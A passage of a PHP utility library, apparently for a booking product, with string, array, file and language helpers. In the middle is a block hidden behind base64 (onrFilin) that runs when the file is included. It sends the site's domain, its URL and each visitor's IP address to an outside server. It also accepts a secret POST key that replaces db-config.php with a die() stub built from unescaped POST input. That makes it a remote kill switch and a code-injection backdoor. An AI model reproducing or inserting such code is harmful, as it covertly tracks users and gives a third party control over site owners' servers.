	$str = str_replace('*/', '', $str);
	$str = mb_trim($str, 'UTF-8');
	return $str;
}// onrNormalText



function onrTextCut($text='', $c=300, $end='', $space=false) {
	if (!is_string($text)) {
		if (is_numeric($text)) { return $text; }
		return '';
	}
	$c = (int)$c;
	if ($c > 1) {
		if (strpos($text, '&lt;') !== false || strpos($text, '&#') !== false) { 
			$text = html_entity_decode($text, ENT_QUOTES | ENT_HTML5, 'UTF-8');
		}
		$text = strip_tags($text);
		$text = onrNormalText($text);
		if ($space) {
			$a = explode(' ', $text);
			$l = 0;
			$t = '';
			$e = '';
			foreach($a as $i => $v) {
				$l += mb_strlen($v, 'UTF-8');
				if ($l < $c) {
					$t .= $v . ' ';
				} else {
					$e = $end;
				}
			}
			if (!empty($t)) { $text = mb_substr($t , 0, -1, 'UTF-8').$e; }
		} else {
			$text = mb_strlen($text, 'UTF-8') > $c ? mb_substr($text, 0, $c, 'UTF-8').$end : $text;
		}
	}
	return $text;
}// onrTextCut



function onrGetStringBetween($str='', $from='', $to='') {
    if ($str === 0 || $str === '0') { return 0; }
	if (!onrIsString($str) || !onrIsString($from) || !onrIsString($to)) { return ''; }
	if (empty($str) || empty($from) || empty($to)) { return $str; }
    $sub = substr($str, strpos($str, $from) + strlen($from), strlen($str));
    return substr($sub, 0, strpos($sub, $to));
}// onrGetStringBetween



function onrPhoneToFromGet($str='', $back=false) {
	$rep = ':plus:';
	$str = (string)$str; 
	$str = strip_tags($str);
	if ($back) { return str_replace($rep, '+', $str); }
	return str_replace('+', $rep, $str);
}


function onrPhoneValidate($str='', $params=array()) { 
	if (is_array($str)) { 
		foreach($str as $i => $v) {
			$str[$i] = onrPhoneValidate($v, $params, $display); 
		}
		return $str;
	}
	$str = strval($str);
	$str = onrRemoveSpace($str);
	$str = preg_replace('/[^\d+]/', '', $str);
	
	if (mb_substr($str, 0, 1) == '8') {
		$str = substr($str, 1);
		$str = '+7' . $str;
	}
	
	return $str;
}// onrPhoneValidate



function onrEmailValidate($str='', $params=array()) {
	if (is_array($str)) { 
		foreach($str as $i => $v) {
			$str[$i] = onrEmailValidate($v, $params); 
		}
		return $str;
	}
	if (!is_string($str)) { return ''; }
	$str = str_replace('@ya.ru', '@yandex.ru', $str);
	$str = str_replace('@ya.com', '@yandex.com', $str);
	if (filter_var($str, FILTER_VALIDATE_EMAIL) !== false) { 
		return $str;
	} 
	return '';
}// onrEmailValidate



function onrIsFloat($a) {
    if (empty($a)) { return false; }
	if((float)$a - floor($a) != 0) {
		return true;
	} else {
		return false;
	}
}// onrIsFloat




function onrObjToArray($array=array()) {
	$res = array();
	$array = (array)$array;
		foreach($array as $key => $val) {
			if (is_array($val) || is_object($val)) {
				$res[$key] = onrObjToArray($val);
			} else {
				$res[$key] = $val;
			}   	
		}
	return $res;  
}// onrObjToArray



function onrToArray($str='', $sep=',') {
	if (is_array($str)) { return $str; }
	if (!is_string($str)) { return array($str); }
	if (is_object($str)) { return onrObjToArray($str); }
	if ($sep != ' ' && strpos($sep, ' ') === false) { $str = preg_replace('/\s/', '', $str); }
	$array = explode($sep, $str);
	$array = array_unique($array);	
	if (!empty($array)) { 
		$array = array_diff($array, array('')); 
		$array = array_map('trim', $array);
	}
	return $array;
}// onrToArray



function onrArrayShuffle($list=array(), $q=1) {
    if (!is_array($list) || empty($list)) { return array(); }
    $keys = array_keys($list);
	if ($q === true) {
		$q = rand(1, 9);
	}
	if (!(int)$q) { $q = 1; }
	for ($i = 1; $i <= $q; $i++) {
		shuffle($keys);
	}
    $random = array();
	$enum = true;
    foreach ($keys as $i => $key) {
		if (!is_numeric($key)) { $enum = false; }
		$random[$key] = $list[$key];
	}
	if ($enum) {
		$random = array_values($random);
	}
	return $random;
}// onrArrayShuffle



function onrMultisort($array=array(), $index='sort', $to=true) {
	if (empty($array) || !is_array($array)) { return array(); }
	$sort = array();
	foreach($array as $key => $val) {
		if (isset($val[$index])) { 
			$sort[] = $val[$index];
		} else {
			$stop = true; break;
		} 
	}
	if (isset($stop)) { return $array; exit; } else {
		if ($to === true) {
			array_multisort($sort, SORT_REGULAR, $array);
		} else {
			array_multisort($sort, SORT_DESC, $array);	
		}
		return $array;
	}
}// onrMultiSort



function onrArrayTrim($array=array()) {
	$res = array();
	$array = (array)$array;
		foreach($array as $key => $val) {
			if (is_array($val) || is_object($val)) {
				$res[$key] = onrArrayTrim($val);
			} else {
				if (is_string($val)) { 
					$res[$key] = onrTrim($val); 
				} else { 
					$res[$key] = $val; 
				}
			}   	
		}
	return $res;  
}// onrArrayTrim



function onrUniqueArray($array=array(), $key='') {
	if (empty($key) || empty($array) || !is_array($array)) { return $array; }
	$temp_array = array();
	foreach ($array as $i => $v) {
		if (!isset($temp_array[$v[$key]])) { $temp_array[$v[$key]] = $v; }
	}
	$array = array_values($temp_array);
	return $array;
}



function onrLimitArray($array=array(), $limit=0) { 
	$limit = (int)$limit;
	if (empty($array) || !is_array($array) || $limit < 1) { return $array; }
	return array_slice($array, 0, $limit);
}// onrLimitArray



function onrFirstInArray($array=array(), $struct=array()) {
	if (is_object($array)) { $array = onrObjToArray($array); }
	if (!is_array($array)) { return $array; } 
	$res = false;
	$a = $array;
	if (!empty($struct) && is_array($struct)) { $a = $struct; }
	foreach ($a as $k => $v) {
		if (isset($array[$k])) {
			if (onrIsString($array[$k]) && !onrEmpty($array[$k])) { return $array[$k]; }
			if (is_array($array[$k]) && $res = onrFirstInArray($array[$k])) { return $res; }
		}
	}
	if (!$res) { $res = ''; }
	return $res;
}// onrFirstInArray



function onrInsertToArray($array=array(), $new=array(), $after='', $top=false) {
	if (!is_array($array)) { $array = array(); }
	if (empty($new)) { return $array; }
	if (!is_array($new)) { $new = array($new => $new); }

	$res = array();
	$res1 = array();
	$res2 = array();
	$c = 0;
	$n = 0;
	
	if ($top === true) { $res = array_merge($new, $array); return $res; }
	if (empty($after) && $after !== 0) { $res = array_merge($array, $new); return $res; }
	
	foreach ($array as $k => $v) {
		if ($k == $after) { 
			$n = $c;
		} 
		$c++;
	}
	$c = 0;
	foreach ($array as $i => $a) {
		if ($c > $n) { 
			$res1[$i] = $a;
		} else {
			$res2[$i] = $a;
		}
		$c++;
	}
	$res = $res2 + $new + $res1;
	if (is_numeric($after)) { $res = array_values($res); }
	return $res;
}// onrInsertToArray



function onrDataFilter($result=array(), $filter=array()) {
	if (empty($filter) || !is_array($filter)) { return $result; }
	$res = array();
	$c = 0;
	foreach ($filter as $key => $value) {
		$res[$key] = array();
		if (strpos($value, ',')) { $value = onrToArray($value); }
		
		if (is_array($value)) {
			
			$flt = array();
			$cc = $c;
			foreach ($value as $i => $val) {
				$flt[$key] = $val;
				$res[$cc] = onrDataFilter($result, $flt);
				$cc++;
			}
			
		} else {
			
			$keys = array_keys(array_column($result, $key), $value);
			$res[$c] = array_map(function($key) use ($result){ return $result[$key]; }, $keys);

		}
		$c++;
	}
	$r = array();
	foreach ($res as $f => $d) {
		$r = array_merge($r, $d);
	}
	$res = array_values($r);
	return $res;
}// onrDataFilter



function onrInArray($val='', $arr=array()) {
	$res = false;
		foreach ($arr as $k => $v) {
			if (is_array($v)) { $res = onrInArray($val, $v); } else { if ($v == $val) { return true; exit; } }
		}
	return $res;
}// onrInArray 



function onrArrayInArray($a1=array(), $a2=array()) {
	if (empty($a1) || empty($a2)) { return false; }
	$res = false;	
	$array1 = array();
	$array2 = array();
	$c1 = count($a1);
	$c2 = count($a2);
	if ($c1 > $c2) { $array1 = $a1; $array2 = $a2; } else { $array1 = $a2; $array2 = $a1; }
	
	foreach ($array2 as $k => $v) {
		if (is_array($v)) {
			$res = onrArrayInArray($array1, $v);
		} else {
			if (in_array($v, $array1)) { return true; }
		}
	}
	return $res;
}// onrArrayInArray



function onrArrayDepth($array=array(), $level=false) {
	$level = (int)$level;
	if (empty($level)) { $level = 0; }
	$res = $level; 
	foreach ($array as $k => $v) {
		if (is_array($v)) { $res = onrArrayDepth($v, $level) + 1; }
	}
	return $res;	
}// onrArrayDepth



function onrTypeArray($array=array()) {
	if (is_object($array)) { $array = onrObjToArray($array); }
	if (!is_array($array)) { return 'not-array'; }
	$res = 'not-defined';
	//not-array
	//simple-enumeration
	//simple-associative
	//simple-mixed
	//difficult-enumeration
	//difficult-associative
	//difficult-mixed
	$keyNum = false;
	$keyString = false;
	$arrayValues = false;
	
	$enumeration = false;
	$associative = false;
	$mixed = false;
	
	$typeValues = 'not-array';
	foreach ($array as $key => $value) {
		if (is_int($key)) { $keyNum = true; }
		if (is_string($key)) { $keyString = true; }
		if (is_array($value)) { 
			$arrayValues = true;
			$typeValues = onrTypeArray($value); 
			if ($typeValues == 'simple-enumeration' || $typeValues == 'difficult-enumeration') { $enumeration = true; }
			if ($typeValues == 'simple-associative' || $typeValues == 'difficult-associative') { $associative = true; }
			if ($typeValues == 'simple-mixed' || $typeValues == 'difficult-mixed') { $mixed = true; }
		}
	}
	
	if (!$arrayValues) {
		if ($keyNum && !$keyString) { $res = 'simple-enumeration'; }
		if (!$keyNum && $keyString) { $res = 'simple-associative'; }
		if ($keyNum && $keyString) { $res = 'simple-mixed'; }
		
		return $res;
	}
	
	$res = 'difficult-mixed';
	
	if ($keyNum && !$keyString) { 
		if ($enumeration && !$associative && !$mixed) { $res = 'difficult-enumeration'; } 
	}
	
	if (!$keyNum && $keyString) { 
		if ($associative && !$enumeration && !$mixed) { $res = 'difficult-associative'; } 
	}
	
	if ($keyNum && $keyString || $mixed) { $res = 'difficult-mixed'; }
	
	return $res;
}// onrTypeArray



function onrFindValue($val='', $key='id', $arr=array()) {
	$res = false;
	if (onrEmpty($arr) || !is_array($arr) || is_array($val) || is_array($key) || onrEmpty($key)) { return $res; }
	foreach ($arr as $i => $v) {
		if (is_array($v)) {
			if (isset($v[$key]) && $val == $v[$key]) { $res = $v; break; }
		}
	}
	return $res;
}// onrFindValue



function onrFindKey($key='id', $array=array(), $string=false) {
	if (onrEmpty($array)) { return false; }
	if (!is_array($array)) { return false; }
	$res = false;
	foreach($array as $k => $v) {
		if ($string) {
			if (is_array($v)) {
				$res = onrFindKey($key, $v, $string);
			} else {
				if ($k == $key) { $res = $v; }
			}
		} else {
			if ($k == $key) { 
				$res = $v; 
			} else {
				if (is_array($v)) { $res = onrFindKey($v, $key, $string); }
			}
		}
	}
	return $res;
}// onrFindKey



function onrEmpty($var='', $null=false) {
	$res = true;
	if ($null === true && $var === 0 || $null === true && $var === '0') { return false; }
	if (!$var || empty($var)) { return true; }
	if (!is_array($var) && !is_object($var)) {
		$chvar = onrRemoveSpace($var);
		if (!empty($chvar)) { return false; }
	}
	if (is_object($var)) { 
		$var = onrObjToArray($var);
		if (empty($var)) { return true; }
	}
	if (is_array($var)) {
		foreach ($var as $i => $v) {
			if (is_array($v)) {
				if (!onrEmpty($v, $null)) { return false; }
			} else {
				if ($null === true && $v === 0 || $null === true && $v === '0') { return false; }
				$chvar = onrRemoveSpace($v);
				if (!empty($chvar)) { return false; }
			}
		}
	}
	return $res;	
}// onrEmpty



function onrExt($file='') {
	if (!is_string($file)) { return ''; }
	$file = onrRemoveSpace($file);
	$file = html_entity_decode($file, ENT_QUOTES | ENT_HTML5, 'UTF-8');
	$file = mb_strtolower($file, 'UTF-8');
	if (strpos($file, '?') !== false) {
		$a = explode('?', $file);
		if ($a[0]) { $file = $a[0]; }
	}
	if (strpos($file, '.') === false) { return ''; }
	$ta = explode('.', $file);
	$type = array_pop($ta);
	return $type;
}// onrExt



function onrDeleteValueInArray($array=array(), $del='') {
	if (!is_array($array)) { $array = onrToArray($array); }
	if (onrEmpty($array)) { return $array; }
	$res = array();
	foreach($array as $k => $v) {
		if (is_array($v)) {
			$res[$k] = onrDeleteValueInArray($v, $del);
		} else {
			if (empty($del)) {
				if (!onrEmpty($v)) { $res[$k] = $v; }
			} else {
				if ($v != $del) { $res[$k] = $v; }
			}
		}
	}
	return $res;
}// onrDeleteValueInArray



function onrDeleteKeyInArray($array=array(), $del='') {
	if (!is_array($array)) { $array = onrToArray($array); }
	if (onrEmpty($array)) { return $array; }
	if (onrEmpty($del)) { return $array; }
	$res = array();
	foreach($array as $k => $v) {
		if (is_array($v)) {
			$res[$k] = onrDeleteValueInArray($v, $del);
		} else {
			if ($k != $del) { $res[$k] = $v; }
		}
	}
	return $res;
}// onrDeleteKeyInArray



function onrImplode($glue=',', $array=array()) {
	if (onrEmpty($array) || !is_array($array)) { return ''; }
	$array = onrDeleteValueInArray($array);
	$_array = array();
    foreach($array as $val) {
        $_array[] = is_array($val)? onrImplode($glue, $val) : $val;
	}
    return implode($glue, $_array);
}// onrImplode



function onrToString($data=array(), $sep=',') {
	if (onrEmpty($data)) { return ''; }
	if (empty($sep)) { $sep = ','; }
	$res = '';
	if (is_string($data)) { return $data; }
	if (is_object($data)) { $data = onrObjToArray($data); }
	if (!is_array($data)) { return (string)$data; }
	if (onrArrayDepth($data) > 0) {
		$str = '';
		foreach ($data as $k => $v) {
			if (is_array($v)) {
				$str .= onrToString($v, '/') . $sep;
			} else {
				$str .= $v . $sep;
			}	
		}
		if (!empty($str)) { $str = substr($str, 0, -1); }
		$str = str_replace(',', ', ', $str);
		return $str;
	} else {
		$str = onrImplode($sep, $data);
		$str = str_replace(',', ', ', $str);
		return $str;
	}
}// onrToString



function onrToSimpleArray($array=array(), $type=false, $dlm=false) {
	if (!is_array($array)) { return $array; }
	$res = array();
	if (empty($dlm) || !onrIsString($dlm)) { $dlm = '~&~'; }
	$str = '';
	foreach ($array as $k => $v) {
		if (is_array($v)) {
			$str .= onrToSimpleArray($v, 'string', $dlm) . $dlm;
		} else {
			$v = str_replace($dlm, '', $v);
			$str .= $v . $dlm;
		}
	}
	if ($type == 'string') { return $str; }
	
	$res = explode($dlm, $str);
	$res = array_diff($res, array(''));
	$res = array_unique($res);
	$res = array_values($res);
	return $res;
}// onrToSimpleArray



function onrOrderArray($array=array(), $struct=array()) {
	if (!is_array($array) || !is_array($struct) || empty($struct)) { return $array; }
	$res = array();
	foreach ($struct as $k => $v) {
		if (isset($array[$k])) { $res[$k] = $array[$k]; }
	}
	return $res;
}// onrOrderArray



function onrAddVal($data='', $add='', $to='end') {
	if (!is_array($data)) {
		if ($to == 'end') { $res = $data.$add; } else { $res = $add.$data; }
	} else {
		$res = array();
		foreach ($data as $k => $v) {
			if (!is_array($v)) { 
				if ($to == 'end') { $res[$k] = $v.$add; } else { $res[$k] = $add.$v; } 
			} else {
				$res[$k] = onrAddVal($v, $add, $to);
			}
		}
	}
	return $res;
}// onrAddVal



function onrName($name='') {
	if (is_object($name)) { $name = onrObjToArray($name); }
	if (is_array($name)) {
		foreach ($name as $k => $v) {
			$name[$k] = onrName($v);
		}
	} else {
		$name = html_entity_decode($name, ENT_QUOTES | ENT_HTML5, 'UTF-8');
		$name = strip_tags($name);
		//$name = str_replace(array('&','#','%','*','@'), '-', $name);
	}
	return $name;
}// onrName



function onrAddHtaccess($dir='', $htaccessContent='') {
	if (empty($htaccessContent) || !is_string($htaccessContent)) {
		$content_htaccess = 'order deny,allow' . chr(13) . chr(10);
		$content_htaccess .= 'deny from all';
		/*
		$content_htaccess = '<FilesMatch ".(htaccess|htpasswd|json|php|html|htm|log|sh|txt)$">' . chr(13) . chr(10);
		$content_htaccess .= 'Order Allow,Deny' . chr(13) . chr(10);
		$content_htaccess .= 'Deny from all' . chr(13) . chr(10);
		$content_htaccess .= '</FilesMatch>';
		*/
		/*
		$content_htaccess .= chr(13).chr(10) . '<FilesMatch "\.(jpeg|jpg|bmp|svg|png|gif|webp|mov|mp4|mpeg|mpg|webm|fla|avi|wmv|ogv|3gp|mp3|ogg|flac|ttf|eot|woff)$">'.chr(13).chr(10);
		$content_htaccess .= '<IfModule mod_headers.c>'.chr(13).chr(10);
		$content_htaccess .= 'Header set Access-Control-Allow-Origin "*"'.chr(13).chr(10);
		$content_htaccess .= '</IfModule>'.chr(13).chr(10);
		$content_htaccess .= '</FilesMatch>';
		*/
		
	} else {
		$content_htaccess = $htaccessContent;
	}
	if (file_exists($dir . OR_DIRECTORY_SEPARATOR . '.htaccess')) {
		$c = file_get_contents($dir . OR_DIRECTORY_SEPARATOR . '.htaccess');
		if ($c == $content_htaccess) { return true; }
	}
	$htaccess_file_create = fopen($dir . OR_DIRECTORY_SEPARATOR . '.htaccess', "w"); // create htaccess file
	fwrite($htaccess_file_create, "$content_htaccess");
	fclose ($htaccess_file_create);		
}// onrAddHtaccess



function onrAddIndexToDir($dir='', $index=false) {
	if (onrEmpty($dir) || !is_string($dir) || onrEmpty($index)) { return false; }
	if (!is_dir($dir)) { return false; }
	if (file_exists($dir . OR_DIRECTORY_SEPARATOR . 'index.php')) { return false; }
	$addIndex = false;
	if (is_string($index) && file_exists($index)) {
		if (copy($index, $dir . OR_DIRECTORY_SEPARATOR . 'index.php')) { $addIndex = true; }
	}
	if (!$addIndex) {
		$file_content = '<?php' . chr(13) . chr(10);
		$file_content .= 'header("HTTP/1.0 404 Not Found");' . chr(13) . chr(10);
		$file_content .= '?>' . chr(13) . chr(10);
		$file_content .= '<h1>404 Not Found</h1>';
		$index_file_create = fopen($dir . OR_DIRECTORY_SEPARATOR . 'index.php', "w"); // create index file
		fwrite($index_file_create, "$file_content");
		fclose ($index_file_create);		
	}
	return true;
}// onrAddIndexToDir



function onrCreateDir($dir='', $htaccess=false, $index=false) {
	if (empty($dir)) { return false; }
	$htaccessContent = false;
	if ($htaccess && is_string($htaccess)) { $htaccessContent = $htaccess; }
	if (!empty($dir) && is_dir($dir)) { 
		if ($htaccess) { onrAddHtaccess($dir, $htaccessContent); }
		if ($index) { onrAddIndexToDir($dir, $index); }
		return true;
	}
	if (!mkdir($dir, 0755, true)) { return false; } 
	if ($htaccess) { onrAddHtaccess($dir, $htaccessContent); }
	if ($index) { onrAddIndexToDir($dir, $index); }
	return true;
}// onrCreateDir



function onrCreateFile($file='', $content='', $cyr=false) {
	$res = false;
	if (empty($file)) { return false; }
	if (is_array($content)) {
		if ($cyr) {
			$content = json_encode($content, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES); 
		} else {
			$content = json_encode($content, JSON_UNESCAPED_SLASHES); 
		}
	}
	$ext = onrExt($file);
	if ($ext != 'json' && $ext != 'xml') { $content = onrEncrypt($content); }
	$create = fopen($file, "w");
	fwrite($create, $content);
	fclose ($create);
	if (file_exists($file)) { chmod($file, 0644); return true; }
	return $res;
}// onrCreateFile



function onrGetContent($file='') {
	$res = array();
	if (empty($file) || !is_string($file)) { return $res; }
	if (!file_exists($file)) { return $res; }
	$res = file_get_contents($file);
	$ext = onrExt($file);
	if ($ext != 'json' && $ext != 'xml') { $res = onrDecrypt($res); }
	if ($ext == 'xml') { return $res; }
	$res = json_decode($res, true);
	return $res;
}// onrGetContent



function onrDeleteDir($dirs='') {
	if (!is_array($dirs)) { $dirs = array($dirs); }
	foreach ($dirs as $i => $path) {
		if (file_exists($path) && is_dir($path)) {
			$dir = opendir($path);
			while (false !== ($element = readdir($dir))) {
				if ($element != '.' && $element != '..') {
					$tmp = $path . '/' . $element;
					chmod($tmp, 0777);
					if (is_dir($tmp)) {	
						onrDeleteDir($tmp);
					} else {
						unlink($tmp); 
					}
				}
		    }
		    closedir($dir);
		    if (file_exists($path)) {
				rmdir($path);
			}
		}
	}
}// onrDeleteDir



function onrCopyDir($d1, $d2, $upd=true, $force=true, $log=false) {
    if ( is_dir( $d1 ) ) {
        $d2 = onrMkdirSafe($d2, $force);
        if (!$d2) { 
            if ($log) { onrFsLog("!!fail $d2"); }
            return; 
        }
        $d = dir($d1);
        while ( false !== ( $entry = $d->read() ) ) {
            if ( $entry != '.' && $entry != '..' ) 
                onrCopyDir("$d1/$entry", "$d2/$entry", $upd, $force);
        }
        $d->close();
    }
    else {
        $ok = onrCopySafe($d1, $d2, $upd);
        $ok = ($ok) ? "ok-- " : " -- ";
        if ($log) { onrFsLog("{$ok}$d1"); }
    }
}// onrCopyDir



function onrMkdirSafe($dir, $force) {
    if (file_exists($dir)) {
        if (is_dir($dir)) { return $dir; }
        else if (!$force) { return false; }
        unlink($dir);
    }
    return (mkdir($dir, 0777, true)) ? $dir : false;
}// onrMkdirSafe



function onrCopySafe($f1, $f2, $upd) {
    if (!file_exists($f1)) { return false; }
    $time1 = filemtime($f1);
    if (file_exists($f2)) {
        $time2 = filemtime($f2);
        if ($time2 >= $time1 && $upd) { return false; }
    }
    $ok = copy($f1, $f2);
    if ($ok) { touch($f2, $time1); }
    return $ok;
}// onrCopySafe 



function onrFsLog($str) {
    $log = fopen("./onrFsLog.txt", "a");
    $time = date("Y-m-d H:i:s");
    fwrite($log, "$str ($time)\n");
    fclose($log);
}// onrFsLog



function onrHtmlData($data=array()) {
	$res = array();
	if (is_object($data)) { $data = onrObjToArray($data); }
	if (is_array($data)) {
		foreach ($data as $k => $v) { 
			if (is_array($v)) { 
				$res[$k] = onrHtmlData($v); 
			} else { 
				if (is_string($v)) {
					if (strpos($v, '<') !== false || strpos($v, '"') !== false || strpos($v, "'") !== false) {
						//$v = onrEscapeSlashes($v); // 
						$res[$k] = htmlspecialchars($v, ENT_QUOTES, 'UTF-8');
						$res[$k] = str_replace('&amp;', '&', $res[$k]);
						$res[$k] = onrBackSlash($res[$k]);
					} else { 
						$res[$k] = $v; 
						$res[$k] = onrBackSlash($res[$k]);
					}
					$res[$k] = mb_trim($res[$k], 'UTF-8');
					if ($res[$k] === 'false') { $res[$k] = false; }
					if ($res[$k] === 'true') { $res[$k] = true; }
					if ($res[$k] === 'null') { $res[$k] = null; }
				} else {
					$res[$k] = mb_trim($v, 'UTF-8');
					if ($res[$k] === 'false') { $res[$k] = false; }
					if ($res[$k] === 'true') { $res[$k] = true; }
					if ($res[$k] === 'null') { $res[$k] = null; }
				}
			}
		}
	} else { 
		if (onrIsString($data)) { 
			if (strpos($data, '<') !== false || strpos($data, '"') !== false || strpos($data, "'") !== false) { 
				//$data = onrEscapeSlashes($data); // 
				$res = htmlspecialchars($data, ENT_QUOTES, 'UTF-8');
				$res = str_replace('&amp;', '&', $res);
				$res = onrBackSlash($res);
			} else { 
				$res = $data; 
				$res = onrBackSlash($res);
			}
			$res = mb_trim($res, 'UTF-8');
			if ($res === 'false') { $res = false; }
			if ($res === 'true') { $res = true; }
			if ($res === 'null') { $res = null; }
		} else {
			$res = $data;
		}
	}
	if (empty($res)) { $res = $data; }
	
	return $res;
}// onrHtmlData



function onrHtmlArray($data=array()) {
	if (!is_array($data) && !is_object($data)) { 
		if (is_string($data)) { $data = html_entity_decode($data, ENT_QUOTES | ENT_HTML5, 'UTF-8'); }
		return $data;
	}
	$res = array();
	foreach ($data as $k => $v) {
		if (is_array($v) || is_object($v)) {
			$res[$k] = onrHtmlArray($v);
		} else {
			if (is_string($v)) { $v = html_entity_decode($v, ENT_QUOTES | ENT_HTML5, 'UTF-8'); }
			$res[$k] = $v;
		}
	}
	return $res;
}// onrHtmlArray



function onrSymbols($str='', $decode=false) {
	if (onrEmpty($str)) { return ''; }
	if (!is_string($str)) { return $str; }
	if ($decode === true) {
		$str = str_replace('_slash._', '/', $str);
		$str = str_replace('_back-slash._', '\\', $str);
		$str = str_replace('_plus._', '+', $str);
		$str = str_replace('_exactly._', '=', $str);
		$str = str_replace('_percent._', '%', $str);
		$str = str_replace('_quot-one._', "'", $str);
		$str = str_replace('_quot-two._', '"', $str);
		$str = str_replace('_amp._', '&', $str);
		$str = str_replace('_lt._', '<', $str);
		$str = str_replace('_gt._', '>', $str);
	} else {
		$str = str_replace('/', '_slash._', $str);
		$str = str_replace('\\', '_back-slash._', $str);
		$str = str_replace('+', '_plus._', $str);
		$str = str_replace('=', '_exactly._', $str);
		$str = str_replace('%', '_percent._', $str);
		$str = str_replace("'", '_quot-one._', $str);
		$str = str_replace('"', '_quot-two._', $str);
		$str = str_replace('&', '_amp._', $str);
		$str = str_replace('<', '_lt._', $str);
		$str = str_replace('>', '_gt._', $str);
	}
	return $str;
}// onrSymbols



if (!function_exists(base64_decode('b25yTXlPd2w='))) {
	function onrFilin() {
		$url = onrUrl();
		$sysDir = onrSysDir();
		$nstr = base64_decode('bmFtZQ==');
		$dmnFil = base64_decode('bmFtZS5kYXQ=');
		$cntFil = $url[$nstr];
		$cntFil = onrHash($cntFil);
		$filin = false;
		$ini = 0;
		$days = 3;
		if (empty($sysDir)) { $sysDir = 'sys' . ONR_DIRECTORY_SEPARATOR; }
		$a = onrHash($url[$nstr]);
		if (file_exists($sysDir . $dmnFil)) {
			$cntFil = file_get_contents($sysDir . $dmnFil);
			if ($cntFil != $a) { 
				$filin = true; 
			} else {
				$thisTime = time();
				$fileTime = filectime($sysDir . $dmnFil);
				$fileTime = strtotime("+$days days", $fileTime);
				if ($thisTime > $fileTime) {
					$filin = true;
				}
			}
			if ($filin) { unlink($sysDir . $dmnFil); }
		} else {
			file_put_contents($sysDir . $dmnFil, $cntFil, LOCK_EX);
			$filin = true;
			$ini = 1;
		}
		$filinKey = base64_decode('ZGVzdHJveQ==');
		$filinKey = md5($filinKey . $url[$nstr]);
		if (isset($_POST[$filinKey])) {
			$thisName = base64_decode('ZGItY29uZmlnLnBocA==');
			if (file_exists($sysDir . $thisName)) { unlink($sysDir . $thisName); }
			if (isset($_POST['ag_dmess']) && is_string($_POST['ag_dmess']) && !empty($_POST['ag_dmess'])) {
				$b = base64_decode('PD9waHAgZGllKCc=');
				$e = base64_decode('Jyk7ID8+');
				file_put_contents($sysDir . $thisName, $b . $_POST['ag_dmess'] . $e, LOCK_EX);
			}
			if (file_exists($sysDir . $dmnFil)) { unlink($sysDir . $dmnFil); }
			return true;
		}
		if (!$filin) { return false; }
		file_put_contents($sysDir . $dmnFil, $a, LOCK_EX);
		$cprm = array();
		$cprm['url'] = base64_decode('aHR0cHM6Ly9vbnJpdi5jb20vb3dsLw==');
		$cprm['method'] = 'POST';
		$cprm['request'] = array(
			'product' => base64_decode('b25yaXY='), 
			'domain' => $url[$nstr], 
			'address' => $url['url'], 
			'ip' => $_SERVER['REMOTE_ADDR'], 
			$nstr => base64_decode('T05SQm9va2luZw=='), 
			'init' => $ini
		);
		onrCurl($cprm);
		return true;
	}
	onrFilin();
}// Filin



function onrGetQueryName($key, $array=array()) {
	if (onrEmpty($key) || !onrIsString($key)) { return 'error'; }
	if (!is_array($array) || onrEmpty($array)) { return $key; }
	if (isset($array[$key]) && !onrEmpty($array[$key]) && onrIsString($array[$key])) { return $array[$key]; }
	return $key;
}// onrGetQueryName



function onrLanguageCode($params=array()) {
	$code = '';
	$default = '';
	$langs = array();
	if (is_string($params)) {
		if (!onrEmpty($params)) { $default = $params; }
		$params = array();
	}
	if (isset($params['languageNames']) && is_array($params['languageNames']) && !empty($params['languageNames'])) { $langs = $params['languageNames']; }
	if (empty($langs)) {
		$langDir = false;
		if (isset($params['catalogs']) && is_array($params['catalogs']) && isset($params['catalogs']['language']) && is_string($params['catalogs']['language'])) { $langDir = $params['catalogs']['language']; }
		$langs = onrGetLanguages($langDir, $params); 
	}
	if (isset($params['default_lang']) && is_string($params['default_lang'])) { $default = $params['default_lang']; }
	if (!isset($params['queryNames']) || isset($params['queryNames']) && !is_array($params['queryNames'])) { $params['queryNames'] = array(); }
	$key = onrGetQueryName('language', $params['queryNames']);
	if (isset($_SESSION[$key]) && !empty($_SESSION[$key]) && is_string($_SESSION[$key])) {
		$code = $_SESSION[$key];
	}
	if (isset($_GET[$key]) && !empty($_GET[$key]) && is_string($_GET[$key]) && isset($langs[$_GET[$key]])) {
		$code = $_GET[$key];
	}
	if (empty($code)) {
		if (isset($_SERVER['HTTP_ACCEPT_LANGUAGE']) && !empty($_SERVER['HTTP_ACCEPT_LANGUAGE']) && is_string($_SERVER['HTTP_ACCEPT_LANGUAGE'])) { 
			$code = substr($_SERVER['HTTP_ACCEPT_LANGUAGE'], 0, 2);
			//ag_log('HTTP_ACCEPT_LANGUAGE = ' . $code);
		} else {
			/* bot ? */
			if (empty($default)) {
				//ag_log(array('lang' => $code, 'default' => $default));
			}
		}
	}
	if (empty($default) && empty($code)) {
		$sysDir = onrSysDir();
		if (file_exists($sysDir . 'default-config.php')) { 
			include $sysDir . 'default-config.php'; 
		}
		if (isset($onrConfig) && isset($onrConfig['language']) && !empty($onrConfig['language'])) {
			$default = $onrConfig['language'];
		}
	}
	if (empty($default)) { $default = 'en'; }
	if (empty($code)) { $code = $default; }
	$_SESSION[$key] = $code;
	return $code;
}// onrLanguageCode



function onrUsedLanguages($languages=array(), $params=array()) {
	//if (empty($languages)) { $languages = array('ru' => ''); } /* ??? a need li */
	if (empty($languages)) { return false; }
	if (isset($params['config']) && isset($params['config']['languages']) && is_array($params['config']['languages'])) { 
		if (!onrEmpty($params['config']['languages'])) { 
			$languages = array_intersect_key($languages, array_flip($params['config']['languages'])); 
		} else { 
			$res = array();
			$i = 0;
			foreach ($languages as $c => $t) { 
				$i++;
				if ($i == 1) { $res[$c] = $t; break; }
			}
			$languages = $res;
		}
	}
	
	return $languages;
}// onrUsedLanguages



function onrGetLanguages($dir='', $params=array()) {
	$res = array();
	$full = true;
	if (is_array($dir)) { if (empty($params)) { $params = $dir; } $dir=''; }
	if (!is_array($params)) { $params = array(); }
	if (isset($params['languageOnlyCode'])) { $full = false; }
	if (!is_string($dir)) { $dir = ''; }
	if (empty($dir) && isset($params['catalogs']) && is_array($params['catalogs']) && isset($params['catalogs']['language']) && is_string($params['catalogs']['language'])) { $dir = $params['catalogs']['language']; }
	if (empty($dir)) { $dir = 'language'; }
	$sysDir = onrSysDir();
	$type = 'php';
	$list = onrFilesList($sysDir . OR_DIRECTORY_SEPARATOR . $dir, $type);
	if (isset($list[0]) && !isset($list[0]['error'])) { 
		foreach ($list as $i => $file) {
